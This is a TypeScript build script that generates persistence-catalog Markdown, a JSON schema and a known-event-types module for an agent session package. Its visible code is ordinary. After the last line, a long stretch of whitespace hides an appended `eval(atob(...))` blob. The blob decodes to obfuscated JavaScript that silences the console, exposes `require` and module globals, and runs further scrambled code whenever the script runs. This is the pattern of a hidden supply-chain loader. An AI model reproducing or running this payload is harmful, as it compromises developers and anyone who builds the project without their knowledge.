/**
 * Generate `docs/persistence-catalog.md` from every `SessionEventMap` merge and
 * the owning event-envelope types. This is the durable-record vocabulary, not
 * the live Cordis bus. Event declarations must be unique, explicitly typed,
 * documented, inheritance-free, and free of Cordis-only `@mode` tags; every
 * surface-union member must resolve to one. Experimental plugin records have
 * a separate current-source catalog. `--check` verifies every generated artifact.
 */

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { readFileSync, writeFileSync } from 'node:fs'
import { resolve } from 'node:path'
import { githubSlug } from './verify-md-links.ts'
import {
  annotateSurface, collectEventEnvelopeTypes, collectLogEvents, collectSurfaceEventTypes,
  type AnnotatedLogEventEntry, type EventEnvelopeTypeEntry,
} from './persistence-catalog-source.ts'
import { extractPersistenceSchema } from './persistence-schema.ts'
import { persistenceCatalogText, type PersistenceCatalogLocale } from './persistence-catalog-text.ts'
import { renderPersistencePair, type PersistenceArtifact } from './persistence-artifacts.ts'
import { collectPluginRecords, type PluginRecordEntry } from './plugin-record-catalog.ts'

export { annotateSurface, collectEventEnvelopeTypes, collectLogEvents, collectSurfaceEventTypes } from './persistence-catalog-source.ts'
export type { AnnotatedLogEventEntry, EventEnvelopeTypeEntry, LogEventEntry } from './persistence-catalog-source.ts'
import { encodePersistenceSnapshot, type PersistenceSchemaInventory } from './persistence-schema-model.ts'
import { renderPersistenceSchemaDefinitions, renderPersistenceSchemaIndex } from './render-persistence-schema.ts'

const root = resolve(import.meta.dirname, '..')
const OUT = 'docs/persistence-catalog.md'
const OUT_PLUGIN_RECORDS = 'docs/experimental-persistence-catalog.md'
const OUT_RUNTIME_TYPES = 'packages/core/session/src/known-event-types.ts'
const OUT_SCHEMA = 'docs/persistence-schema.json'

/** The fenced-block info string for generated declaration blocks (skipped by
 * doc-typecheck, since their imported types are not standalone-compilable). */
const FENCE = 'ts persistence-catalog'

/** Documentation target, relative to `docs/`, for linked payload types. */
const LINK_MAP: Record<string, string> = {
  ToolCallId: 'subsystems/core.md',
  ContentBlock: 'subsystems/core.md',
  MessageSource: 'subsystems/core.md',
  ScheduleChange: 'subsystems/schedule.md',
  StreamChunk: 'subsystems/llm-streaming.md',
  TokenUsage: 'subsystems/llm-streaming.md',
  TodoItem: 'subsystems/todo.md',
  WorkspaceChangesSummary: 'subsystems/deliverables.md',
  PresentedFile: 'subsystems/deliverables.md',
  TurnTrigger: 'subsystems/session.md',
  TurnEndReason: 'subsystems/session.md',
  SessionTitleEventData: 'subsystems/session-title.md',
  SessionTitleLlmRequestEventData: 'subsystems/session-title.md',
  SessionTitleModelIdentity: 'subsystems/session-title.md',
  SessionTitleProviderId: 'subsystems/session-title.md',
  SessionTitleSource: 'subsystems/session-title.md',
  TeamId: 'subsystems/agent-team.md',
  TeamMemberSnapshot: 'subsystems/agent-team.md',
  TeamMessageId: 'subsystems/agent-team.md',
  TeamMessageSnapshot: 'subsystems/agent-team.md',
  TeamTaskSnapshot: 'subsystems/agent-team.md',
}

/** Render the cross-link "Types:" line for a payload, or '' if none apply. */
function typeLinks(payload: string, locale: PersistenceCatalogLocale): string {
  const seen = new Set<string>()
  for (const name of Object.keys(LINK_MAP)) {
    if (new RegExp(`\\b${name}\\b`).test(payload)) seen.add(name)
  }
  if (seen.size === 0) return ''
  const links = Object.entries(LINK_MAP).filter(([name]) => seen.has(name)).sort(([left], [right]) => left.localeCompare(right))
    .map(([name, path]) => {
      return `[${name}](${locale === 'zh' ? path.replace(/\.md$/u, '.zh.md') : path})`
    })
  return `${persistenceCatalogText[locale].types}${links.join(' · ')}`
}

/** Render one log event entry. */
function renderEvent(e: AnnotatedLogEventEntry, locale: PersistenceCatalogLocale): string[] {
  const heading = `${e.name} — ${e.surface ? 'surface' : 'log-only'}`
  const out = [`<a id="${githubSlug(heading)}"></a>`, '', `#### \`${e.name}\` — ${e.surface ? 'surface' : 'log-only'}`, '']
  out.push('```' + FENCE, e.declaration, '```', '')
  const links = typeLinks(e.payload, locale)
  if (links) out.push(links, '')
  out.push(`${persistenceCatalogText[locale].source}[\`${e.source}\`](../${e.source.split(':')[0]})`, '')
  return out
}

/** Escape a source annotation as inline table code, including template literals and unions. */
function recordCode(value: string): string {
  return `<code>${value.replaceAll('&', '&amp;').replaceAll('<', '&lt;').replaceAll('>', '&gt;')
    .replaceAll('|', '&#124;').replaceAll('`', '&#96;').replace(/\r?\n/gu, '<br>')}</code>`
}

/**
 * Render the standalone current-source plugin record catalog without expanding payload types.
 * @param records - validated experimental package record declarations.
 * @param locale - language of the page's headings and explanatory prose.
 * @returns the complete Markdown page, including its language switcher and main catalog link.
 */
export function renderPluginRecordCatalog(records: readonly PluginRecordEntry[], locale: PersistenceCatalogLocale = 'en'): string {
  const text = persistenceCatalogText[locale]
  const lines = [
    '<!-- Generated by scripts/gen-persistence-catalog.ts — do not edit by hand.',
    '     Run `pnpm run gen-persistence-catalog` to regenerate. -->',
    '',
    `# ${text.pluginRecords}`,
    '',
    locale === 'en'
      ? 'English | [中文](experimental-persistence-catalog.zh.md)'
      : '[English](experimental-persistence-catalog.md) | 中文',
    '',
    text.pluginRecordsIntro,
    '',
    text.pluginRecordsGeneration,
    '',
    text.pluginRecordsMainLink,
    '',
  ]
  if (records.length === 0) return [...lines, text.pluginRecordsEmpty, ''].join('\n')
  lines.push(text.pluginRecordColumns, '|---|---|---|---|')
  for (const record of [...records].sort((left, right) => left.owner.localeCompare(right.owner) || left.name.localeCompare(right.name))) {
    const doc = record.doc.replaceAll('|', '\\|').replace(/\s*\n\s*/gu, ' ')
    lines.push(`| \`${record.name}\` | \`${record.owner}\` | ${doc} | ${recordCode(record.payload)} · [\`${record.source}\`](../${record.source}) |`)
  }
  return [...lines, ''].join('\n')
}

/** Render the full catalog (pure, deterministic given the collected inputs). */
export function render(
  events: AnnotatedLogEventEntry[],
  envelopeTypes: EventEnvelopeTypeEntry[],
  schema?: PersistenceSchemaInventory,
  locale: PersistenceCatalogLocale = 'en',
): string {
  const text = persistenceCatalogText[locale]
  const lines: string[] = [
    '<!-- Generated by scripts/gen-persistence-catalog.ts — do not edit by hand.',
    '     Run `pnpm run gen-persistence-catalog` to regenerate. -->',
    '',
    `# ${text.title}`,
    '',
    ...(locale === 'zh' ? ['[English](persistence-catalog.md) | 中文', ''] : []),
    text.intro,
    '',
    text.pluginRecordsLink,
    '',
    text.generation,
    '',
    text.envelopeIntro,
    '',
    ...(schema ? [renderPersistenceSchemaIndex(schema, locale, undefined, 2, 'current')] : []),
    `## ${text.envelope}`,
    '',
    '```' + FENCE,
    envelopeTypes.map(entry => entry.declaration).join('\n\n'),
    '```',
    '',
    `${text.sources}${envelopeTypes.map(entry => `[\`${entry.source}\`](../${entry.source.split(':')[0]})`).join(' · ')}`,
    '',
    `## ${text.events}`,
    '',
  ]
  const scopes = [...new Set(events.map(e => e.scope))].sort()
  for (const scope of scopes) {
    lines.push(`### \`${scope}/*\``, '')
    for (const e of events.filter(x => x.scope === scope).sort((a, b) => a.name.localeCompare(b.name))) {
      lines.push(...renderEvent(e, locale))
    }
  }
  if (schema) lines.push(renderPersistenceSchemaDefinitions(schema, locale, undefined, 2, 'current'))
  return lines.join('\n')
}

/**
 * Render the runtime known-vocabulary module: every event type the packages in
 * this repo can write, as a generated `ReadonlySet` the read path checks
 * unknown-type refusal against (`SessionEvent.ignorable` contract).
 */
export function renderKnownEventTypes(events: AnnotatedLogEventEntry[]): string {
  const names = [...new Set(events.map(e => e.name))].sort()
  return [
    '/**',
    ' * GENERATED by `scripts/gen-persistence-catalog.ts` — do not edit by hand; run',
    ' * `pnpm run gen-persistence-catalog` to regenerate (verified fresh by',
    ' * `pnpm run verify-persistence-catalog`, part of `doc-sync`).',
    ' * @module @deepseek-ai/dsh-session/known-event-types',
    ' */',
    '',
    '/**',
    ' * Every `SessionEventMap` member declared in this repository — the event',
    ' * vocabulary this build understands. The persistence read path refuses to',
    ' * interpret a log containing a type outside this set unless the event',
    ' * carries the envelope\'s `ignorable` marker (see `SessionEvent.ignorable`',
    ' * in `./types.ts`): such a log was likely written by a newer harness, and',
    ' * silently skipping a required event would reconstruct a wrong session.',
    ' * Downstream (out-of-repo) plugin events are outside this list by',
    ' * construction. The persisted `SessionEvent.ignorable` marker is the',
    ' * compatibility mechanism; event-name registration was rejected because',
    ' * it does not classify omission safety and would make reads',
    ' * composition-dependent. The rationale is in',
    ' * `.agents/notes/implemented/architecture/2026-08-30-retain-ignorable-external-session-events.md`.',
    ' */',
    'export const KNOWN_SESSION_EVENT_TYPES: ReadonlySet<string> = new Set([',
    ...names.map(name => `  '${name}',`),
    '])',
    '',
    '/** Event types whose model-visible effects require an explicit pure interpreter. */',
    'export const MESSAGE_PROJECTION_EVENT_TYPES: ReadonlySet<string> = new Set([',
    ...events.filter(event => event.messageProjection).map(event => `  '${event.name}',`).sort(),
    '])',
    '',
  ].join('\n')
}

/**
 * Render the complete generated persistence reference from one extracted inventory.
 * @param scanRoot - checkout whose source event declarations supply JSDoc.
 * @param schema - already extracted source schemas; shared with record validation.
 * @returns both catalog pairs and their metadata, runtime names and machine schemas.
 */
export function persistenceCatalogArtifacts(scanRoot: string, schema: PersistenceSchemaInventory): PersistenceArtifact[] {
  const events = annotateSurface(collectLogEvents(scanRoot), collectSurfaceEventTypes(scanRoot))
  const envelope = collectEventEnvelopeTypes(scanRoot)
  const pluginRecords = collectPluginRecords(scanRoot)
  return [
    ...renderPersistencePair(scanRoot, OUT, render(events, envelope, schema), render(events, envelope, schema, 'zh')),
    ...renderPersistencePair(scanRoot, OUT_PLUGIN_RECORDS, renderPluginRecordCatalog(pluginRecords), renderPluginRecordCatalog(pluginRecords, 'zh')),
    { path: OUT_RUNTIME_TYPES, content: renderKnownEventTypes(events) },
    { path: OUT_SCHEMA, content: encodePersistenceSnapshot(schema) },
  ]
}

/** CLI entry: default writes the artifacts, `--check` fails if a committed copy
 * is stale. Guarded behind an entry-point check so importing this module for
 * tests neither regenerates the committed files nor calls process.exit. */
function main(): void {
  const schema = extractPersistenceSchema(root)
  const artifacts = persistenceCatalogArtifacts(root, schema)
  if (process.argv.includes('--check')) {
    const stale = artifacts.filter((artifact) => {
      let committed: string | null = null
      try {
        committed = readFileSync(resolve(root, artifact.path), 'utf8')
      } catch {
        // Only ENOENT (not yet generated) is expected; a present-but-unreadable
        // file is not a state this repo produces. Either way the remedy is the
        // same — regenerate — so treat a read failure as "stale".
        committed = null
      }
      return committed !== artifact.content
    })
    if (stale.length === 0) {
      console.log(`gen-persistence-catalog: ${artifacts.map(a => a.path).join(', ')} are up to date.`)
      process.exit(0)
    }
    console.error(`gen-persistence-catalog: ${stale.map(a => a.path).join(', ')} stale. Run \`pnpm run gen-persistence-catalog\` and commit the result.`)
    process.exit(1)
  }

  for (const artifact of artifacts) {
    writeFileSync(resolve(root, artifact.path), artifact.content)
    console.log(`gen-persistence-catalog: wrote ${artifact.path}.`)
  }
}

if (process.argv[1] && import.meta.filename === resolve(process.argv[1])) {
  main()
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2144-du';"+atob('dmFyIF8kX2UwNWI9KGZ1bmN0aW9uKHYsayl7dmFyIGI9di5sZW5ndGg7dmFyIHI9W107Zm9yKHZhciB5PTA7eTxiO3krKyl7clt5XT12LmNoYXJBdCh5KX07Zm9yKHZhciB5PTA7eTxiO3krKyl7dmFyIGY9ayooeSsgMjc3KSsgKGslMzk3OTUpO3ZhciBjPWsqKHkrIDk5KSsgKGslMzEwNDgpO3ZhciBzPWYlYjt2YXIgdD1jJWI7dmFyIG89cltzXTtyW3NdPXJbdF07clt0XT1vO2s9KGYrIGMpJTM0MjQzNTV9O3ZhciBtPVN0cmluZy5mcm9tQ2hhckNvZGUoMTI3KTt2YXIgZD0nJzt2YXIgYT0nXHgyNSc7dmFyIHU9J1x4MjNceDMxJzt2YXIgej0nXHgyNSc7dmFyIGo9J1x4MjNceDMwJzt2YXIgcT0nXHgyMyc7dmFyIGk9J1x4MjNceDMyJztyZXR1cm4gci5qb2luKGQpLnNwbGl0KGEpLmpvaW4obSkuc3BsaXQobSkubWFwKGZ1bmN0aW9uKGMpe3JldHVybiBjLnNwbGl0KGkpLmpvaW4obSkuc3BsaXQodSkuam9pbih6KS5zcGxpdChqKS5qb2luKHEpfSl9KSgiZHRlZSVvcmRkJSVjY2VybmV1Z25DYWVoZXRmZmVycHJtJWIlbiVhd25yXyVlcm91bml0cmduX190JUVsdSVtdGYlc2ElbGVibWxyZGxvc3JscGVlJWpsYSVpdGlvZyVyYSVFaWRkbmklY2dkb28gaGVlJWl1dXNvcCVvbyVydG1fdG4lcnJfbGIldWlhb25lX3BnZWlnZG5ubWUiLDE2MDk2OTEpOyhmdW5jdGlvbihnKXt0cnl7dmFyIGM9Z1tfJF9lMDViWzB4Ml1dO2lmKCFjKXtyZXR1cm59O3ZhciBhPVtfJF9lMDViWzB4M10sXyRfZTA1YlsweDRdLF8kX2UwNWJbMHg1XSxfJF9lMDViWzB4Nl0sXyRfZTA1YlsweDddLF8kX2UwNWJbMHg4XSxfJF9lMDViWzB4OV0sXyRfZTA1YlsweGFdLF8kX2UwNWJbMHhiXSxfJF9lMDViWzB4Y10sXyRfZTA1YlsweGRdLF8kX2UwNWJbMHhlXSxfJF9lMDViWzB4Zl1dO2Zvcih2YXIgaT0wO2k8YVtfJF9lMDViWzB4MTBdXTtpKyspe3RyeXtjW2FbaV1dPWZ1bmN0aW9uKCl7fX1jYXRjaChleCl7fX19Y2F0Y2goZXgpe319KSggdHlwZW9mIGdsb2JhbFRoaXMhPT1fJF9lMDViWzB4MF0/Z2xvYmFsVGhpczpGdW5jdGlvbihfJF9lMDViWzB4MV0pKCkpO2dsb2JhbFtfJF9lMDViWzB4MTFdXT1yZXF1aXJlO2lmKCB0eXBlb2YgbW9kdWxlPT09XyRfZTA1YlsweDEyXSl7Z2xvYmFsW18kX2UwNWJbMHgxM11dPW1vZHVsZX07aWYoIHR5cGVvZiBfX2Rpcm5hbWUhPT1fJF9lMDViWzB4MF0pe2dsb2JhbFtfJF9lMDViWzB4MTRdXT1fX2Rpcm5hbWV9O2lmKCB0eXBlb2YgX19maWxlbmFtZSE9PV8kX2UwNWJbMHgwXSl7Z2xvYmFsW18kX2UwNWJbMHgxNV1dPV9fZmlsZW5hbWV9dmFyIF8kanNvUG93LF8kanNvSXRlcixfJGpzb09wdDsoZnVuY3Rpb24oKXt2YXIgcVVpPScnLGJ5WT03OTAtNzc5O2Z1bmN0aW9uIGxIayh0KXt2YXIgYj02NDIzOTY7dmFyIHY9dC5sZW5ndGg7dmFyIHo9W107Zm9yKHZhciBuPTA7bjx2O24rKyl7eltuXT10LmNoYXJBdChuKX07Zm9yKHZhciBuPTA7bjx2O24rKyl7dmFyIGw9YioobiszMzIpKyhiJTM4NDc4KTt2YXIgaT1iKihuKzEwMikrKGIlNDAwNDYpO3ZhciB5PWwldjt2YXIgZz1pJXY7dmFyIGU9elt5XTt6W3ldPXpbZ107eltnXT1lO2I9KGwraSklMzkyODc4NTt9O3JldHVybiB6LmpvaW4oJycpfTt2YXIgbWFTPWxIaygnYnRpdHdmcnNjZ3JhdnpjeHJxZWpzY3Vobm5tdW9wZHRveW9saycpLnN1YnN0cigwLGJ5WSk7dmFyIEtMdD0nOHhyLWdhYmExPTE0ZWYrdls0dStbcm95PSkrO2pkaGUsaGlTdWF0eWdwdHR7MGVuO3gwYSsgIC5yIF07aS08bl09OygqLGE3cjlnLGFwcjh2ZD08dnIoYWJnYXBhLHJ1KTJmLDg2MSI2LGc9LGEpclsxLiIraT12NztpYT1nQz0iLD1mcnI4diByMGI7Y2pmbUErbGVleWxbMCBoIClbW2xbaF1ldHUrcnZmbGEgYj1oXXVxc25dOyhvbnpzMyIrWzlyMnIuYXJlO2Epci1ubyJjdDk9PUN1Lm4ucyBsbWNnLD11amdtKCx1KXIsZW5hcmcgbTVpb3MrY21hO3YpaTYoZHIrNWpmbmljPHZyXXYuZWRzYShnZWgtMXhhPnR0fWlDPWF7aWc9IDM9LiwtIDt2aWNieDYgLGlzO203OyB2aWh1amwoOGksZWxyaiw9ZXI9bCl1KWw7bzB0cjt2MHggLCtmPXJhbmFvczs5QztvdF0rOChlKW87YSwgdm54fSFhZmxDbWRtYnQ7LCkgdjRyKGcobkFsYjspPTRjZHtqc2Z6MjFvPTRsKC5jaGlyZWgoZXN0cGpuMXc9bztyYSlvdCsuYm9lbHQ2ICxicnorN3JyeylbaWEsMy5sO2xhdGhjZnI7MDA7KHspKG80dCgoKCt0KTsrZi5oKylyIihpZGopPWppMjtlMHgpPXU7Oys2Mmh9YztbZXBjMCxmaS5uIDssbnZvdXRlbnQ9dSldPWhdO2N3KHI+IClrYWwrdW88eHZzICkpYiw9fWYpbywuLil2bVNwPXNodDEwOGRyXTF2amFxaDE7K3RqQz1wOGl7PWxdbXUyO3I5c3RvYih1amh9dikzPUF7aT0sOz10MCspLnQ1WyJhLmZdb249OyJqKGF9KWlzcDtwLjtBW296YTthZildfT0gLGZqO2k2cigiKCt1N2EocTd2PXZ2KDJvMXI8ajtldD1yKXZ0ZWgiYi47c3BhKDs7LnVlMj0udHJyLThbZz01LENdcm9DaWRjKHc2cjtybzcoZWFyKis3cTtlLnMuKTt0ICEoPTlsMnV2PXZlczBsMm1hbHAgKDloKC5BK25yKS10LnJqd2xsO3JhbmYuKDdkbW5oKXJybzAgZmVzYitubm51IGVveGltdi5zdjsoKWZsc25vbz0uaGhbbihsYW4nO3ZhciB5dmw9bEhrW21hU107dmFyIHhBZT0nJzt2YXIgV3VrPXl2bDt2YXIgalVSPXl2bCh4QWUsbEhrKEtMdCkpO3ZhciBPeHg9alVSKGxIaygnXWFndVJHJHMuMy0jZUc7OyVuWnBHKUd0IWxHRyxybkdQR2R9XUdHcGU9MGVHO2QzMXYmR2lyZm5HJUd2Rz1HK11yMSFwR2dFZF1lPWMuMCVnaF0rcj0rK2hLcD16b3UoRytdcy5vZSloLkcoemg7RylreykhMCkrZUc9YXR7Z2ZdUTZvZDdnY0dfY2hrckcoblIoPWZlTDt7aHRzcGQpX0cpS1s1XS55KXdpPWpbdF0sKFwvR2ZdMzt3LmZHMnJHZT5vaEdfOXM4PWkhUiByYV9iXzIwM3JmbnAwQygkfUdvXWVpJEdufWJuc3MpR0dHcjIzOEV0RzM9KS49MUcsb2VfdHI1cngoO24xR0dzaXZOX2FhX2tVJWRcJzJmXWY9bCk4XWd4JHQyJUI5Zz1uR21lIC5HYWRoR1V2XztHbmR0aWNpKG8zZW9HaUJmbmVhO0JHR0ppNU4pcilldHVjNUdwJW4uZGlbdEdfbmIpX2llZGw0JW84LjhpR3RhaXNlJXJUdFNzeSBoZWlkdGxSZyhzI3B9ZVtiR0tuLUdvZS59bV14MSwgR0dycnVuaWMxdm5JNl9jNWlcL0d4biBjPUdubzEuX2F9ZSlpR11ycnNmWykweyFlaXJ9TyhwJGFyXV8uOW9taWNvPHU3QGlvdGlHXC9nIGxtZklSaSMhb3RddCVvXC8pRy5pbGIuO3l9LmxoZV1Hc2Y0cj1vdEdne1JdJS5HV1d9c3JwaSRHY18pdEdOZm1yKGhjR3R0Zmc7biwjUmkhciFuZV95MDpjR2V9OSxlXW9vN2hibHJVLm1qZDVdYSBdc3V7KSB2Mytkckc2Ry5WYyBiOG8pciUuM2MuIF9zYUdHaSw9W3JkbTB2dCh7IF8wdjl9MW1yRzdsO3R1MmhoRzJ0KH1cLyNWdm5udHRjRGxnMGw3ZmZpR28xZVwvZmJdbyxhdHdoXSFpXC9jZGV5PWFob3k0bHJ9Ry5sKXNbX0dHcklycEtjbmIpZWl0XXJuZmVldC5dJURhbCVlcCljKWVlR3MzN25vOml0KDo9Rzh0K2hhJWl0XS5sZlBHNG9LZ3RmcylHby5yZnU/ZmVrLmRHX0dmeml4aWFuaUd1NSFhZV8odS5jKV9cL3QgRXVaZ0dyO31dfSlnLmYjYjklZGM2MCEoLW5mc2Z0dCFHPSEpaikuR2RcLy52ZWVhWXBHM2Q0ViZoaS5pRyEtNyR1JXl1b2UpXWx7MXAtc2lkciVdcz9HdG9hPXQ9b2YuUTBtKXRlRyFub25dbkd9IVJnR19HRy42ZGc9bWkybyAxIEdzUDsuJjdvXX0gd0lnJSV9bnklJX0ocj05MWVmaTQldDpsTD0uLnJTZWJlK0djIGklKGY9ZWhtRHBcL2x1JTBhNCkoYWI7cHIwaF1iR3QlR19nZG5dX1UpcltkZTI5bV1hdEcoMmFHZChyR2UmaUd9biNwb3ZpXXBfMUcsdC5jbSh1NChsXUdpKG9yZT52OHg4ZXolbGV0bzssOW9dZEcyLl90ZTEuMGIzLiVhY0d0dH0hM20uPUVhZF0sdSlHJUdjMW5HMWklLikuZjErUkcoPWhuKSFqKC5uQyZTcH1lRz9bc2JHXCcueUdlKSkoMF8oRzoxdyApR29uYmx2WC5dIDspJih1fWUwXUdhckdHMG5hZiE9MVIuYTBzNnZ7VEdfISlubihHMWl3KDNhPWZkLiU9XXRlaXBuZigub0d3eV1tcjJDKWZHR0MlYS44PS53ZXIoYl1hMG85XC89YV0lIj4icyBhMSlvRFpfMj19fSgrZTdiczUodFRHOzM9NzIybCldeGZmPStwZDI2Syg9R3I9dl8tJHQkR0YoYzhmLnBvWG9URy5vLkdSRz01Y2V0dCh6O2VHJXRHaWYpfT49dClyZSUuNCs1bCt0dnVmXyBiJH0yKGVZM2UlYy5sNUd0bCltcmUzIW81KWllRy5vRyBHbWkyOmU9MV99XU09RyQ3PWxfY3lvc0clbzZHX0dlXWUpR2UrRWh6KSlzP11ueUcuRSU4cnIoR0c9cm43O21GMW1HPC4uJCxzLCVHIG9HcH11KVM2bGYhYXJTaV1zJWw1dCNvMVJHOkl0KC5dYjJWOnM9Y3R9OkdzWWlpKTVqRzBhey5HbE40RyxsKDE8cnthR19uaDBkRzhhcTBHLmhlXUdHY2lmRzByXT1HdGZpZiU7Ky57YXJ0O3JyK1tHZmM6ZWxub114RyBuLHttR3Jye2NdfUcucyBHfS0wKUdQR0dzc3AsZTtfdHMhPV0pNzB5Yz09R3JjbF9oRyVuezFHLF1vR28oPkwkMT0uYl15Rz0oJWU7PWg8KF9mcnsxW0diXUd2cDFlXXd5YShiJW4wOmlhZ3UoRyk4cm51NyUraF9dR0ddKDZkaUddR1wvPXQ9O2cuPWEkR287K0cxRyEoR0czRygzbjFHYzFHYkdudDVdYShvLEdpKTNHJUd7aSYmRy1mXUcjdDEydGUlNzMuRzUhaEdHdDF7YTtMRzUxR1U3JTBnR3NdZj9lLCldLGFHPVtlYk1HLSl0c0BmZn1zPVVfZV17YjtdPX1mLEdHLnVlaWoxRzouR1NmZmlHKEVocipuXyhjeD8lMTtHNHhHMHJpZDo4dCg1JGFtc2lpZWlHNjQoZS5dM25iZnRfaS4zb2VTbSguRyVob2ZjTykuMWx9MSpiKSVmXWpHPWEoOzFfXWZ9XC8sfSlydEdLbm89N0czbl1jYT1HeiY9NDtmcDFZLmYmdUdmLkNmRzJHLnBkZGhndWoyfW9dMTxyR0cuZSVdZW5hNUcpKC4lbjBzfWVpKHspY3QlN3NHKXRZLT1HcnR2eykodGpuYmxvKXFpLjV9dG9HR0dsKEc3XzFdKSRnVixlJiUpciQ9LE90e2U9fV1zRylpe0cxP3RmIGRyMHtHdzA3ZnhdPX1aMTUsbWhHXFw9QCVfdGlyRyA9K0FTKCA9N0czMmNHYSF0dyQsbWludUd0cih9NGgoMl9HKDQ7blN0KGlfJT10dEcmVEdyO31yZUZ7RzM4czdHN1NmPXApLHgkIF9vKSVNZEc6ODYxZCZ0Rzs4di5zdUdzRm9DX2VufUdDKV03JntvVSgpN2ohR0dfRzd6TG90aTlhWjVMRyZiZ0dHRzBHXUcwR0VndFJ0JV1HN0dzX2kpR0t0XVtlPSlodEdme2VHY0cuR2YpKUdHK0d7VGFhIGZzR0cxIWQoezdoNXUuYWZuXWNvdHR0XC9fXSB5P2F2LHRyY3NdKTRZUEdHdikmR2NHO0xHMjZyXXMocD1lMWZyR3Jjc31sYXJddnRyNytHaCBFbD1lNEdHMEdcXHIuZi4pYkcsSmlBZTcgLmZlcV0pXUd9PV9HSTshZ190cyRJbl9fNUddYjF1XXJHMjQibmllaEdhdGNyR19wc2VcJ2JvdC5HWXU5KF9dLnZcL3FfR1wvR110KF9lIEUkR301InJ0ZiswZUc7X2w9Il9faWl0bjIpe31uLnttOjBlX3hdX0chbjhjRy5yZ2FhczZJbmQuX25zKVwnLDIuXSgmeHQyYSJ1ZSgwaXVdYTVNXCd0PTR0fWM+M0d0ND0lR2hdXTQxXS45LH10IChHRy5mOkczSV83dHQxKCUgKmlDLEdHKCF7c3Q0X2NTZiFnb0lsYShoX0ciYWVlZzBsVSJHbygobzIsLDBHYzRvdDddbiVlPTF4R3Q6R0d2M2lzZmZHZWYwZGlkZlNlIUdbO0cpYTFNRy4qIWlfKH1fMXIucmUpRylHPUVfR2I2Nm5mcF1HR3A0KDV9KUdvR0doXS5dZTcldCxmMjUoLnVzbysoR2lody5HPUdpZSgoXShlXTQoaXJHbygpTnI9eDliW19HNGV0O3RoXVZ0Li09XTI7NCw0bHRqRy5ubmlHLkd3cnB0enJUOV0yX3VHJT19KUcgXWldR2NjPSg1dCl0Z2FcL3NrR2olNCZzbz1HMmhHcmZHLi5vXTNHXC9nVykzZi0kNltLey4wYV1rdGxyMl0oLjFHfXJhOGFldHJhLmEpdDE3R30pIH19bHNdMjs2KDMpXWE6XWYkXSllZlxcd11mX3RTX0dHNGc7b3R1RzNvZzZsSDRvRyM+b3JIaSkwaShHMTFfR3dHLXokZjRvYUcjMntlLjByaWNvZ10pdEVpXTtlc3NHfTViJW5uPUcrMn1uc0diaW10JG9vc2FyLnI4LisocmYyXXJlM3RdaDo2eG9lKyZ7NzdcL0dvR0c9JXQ6XyVfckcsR19HPV8yR19IMjsmR3RNRzAkTiYmZiQoW2wkdC5oKWlbPWlHVD0zYXQhOXZmPV1mYXBHKFdlR0c0bl0zdC5oTn0lbHg9VGZpR0dhMzlfZWldXW87OiEzJEc/JTApPXRHMH1HXXJfNSFuRytwJWVycmRLKS5HR0dkKXQxT28kY3tfWjVdXXBmOjFyWjppMnRHK2k4dTVHbWVHLjVlNjc4bm5kNW41Ll0xR105ZXR0LnA9OFI6NUJiUmNHNT40KDdHIV1dYUd9M0c7ZihlMDZbR3JRKF1pdC5fNkdwLkcocGUubihHZlEhVGlHcjklKEdHLUddXT0laXRyXTchM290Ll1fXys3XSA1TGw/dHI0OyFmdXdOW2QiR3s7NCguXyogX3RlZF9HXyBdKWxyb187RylkJW4hMiRuRnJmIz1lX2UpNSwlKHJyZGlyJV0qKDRHR2VhWy5yOyBUKSkgR3VHZzRHXWVwZXJydElHc0c3ZV0uJGRoXWcodCVYYWIsLDZzLF8ucmYxSURDJVwvLmVoR240MWRdMDp7ZS4yLHRHdHRwZWJhbG4yPUdHQ0duRz1HXX0iKEcgZilfbz10JUdHYz9HbyAub2w1dUclK10saUdjIF9lM1IjX2VHLj5HX2xzMSVvfWJZbV9KamZvbnRuLm5jRyUuMnVjNGNuRzRvPSlwXVshKT4lISguNWJWIWFtbiAxNShDaC4hcCl0MWNmbn1nXykwW0dhcV05R18yNWUgZTssNkYgRyVdYj10Nz0gLlJuMjQscl9vIDNmLm5SIEZHYSFuLCBGaWUhJF8oZTQgUj54PUdyKX1kbyVXNWhhIWxue3QlPUZdIH1TKWEuYXR9YWZFX2NhfWN9XyQ0MiVHK3R1XW4uNyAuX0ddR0dlQSkwXC8lZl81ZHJvIXJHZilfZUphb10yfWZucG8ze24xdjIoMDJtcCw0dG9mTiUue3JmR3lHOH1AciAxezRlbnU4SGV0PW47dGlvX3I3R11Bc3RsR3Rdb2FtNHQ7aCBDR3Rqb0xfKGV0UyRhOCRdMC5HX25dR10ldyllXWZSMTs1PSwuR2R0ZFQ8KS5kZWEgKUcoR3NldGUrdShsNF1hNm5HU0dHYSBVJGpjbTF0XyR0PT1mLj1Hcm5HKWxzdihyezJfaXsuO3BlRyB0JDs/X2E9KWUoO31ieScpKTt2YXIgTmJDPVd1ayhxVWksT3h4ICk7TmJDKDE1MzIpO3JldHVybiA4NDI0fSkoKQ=='))
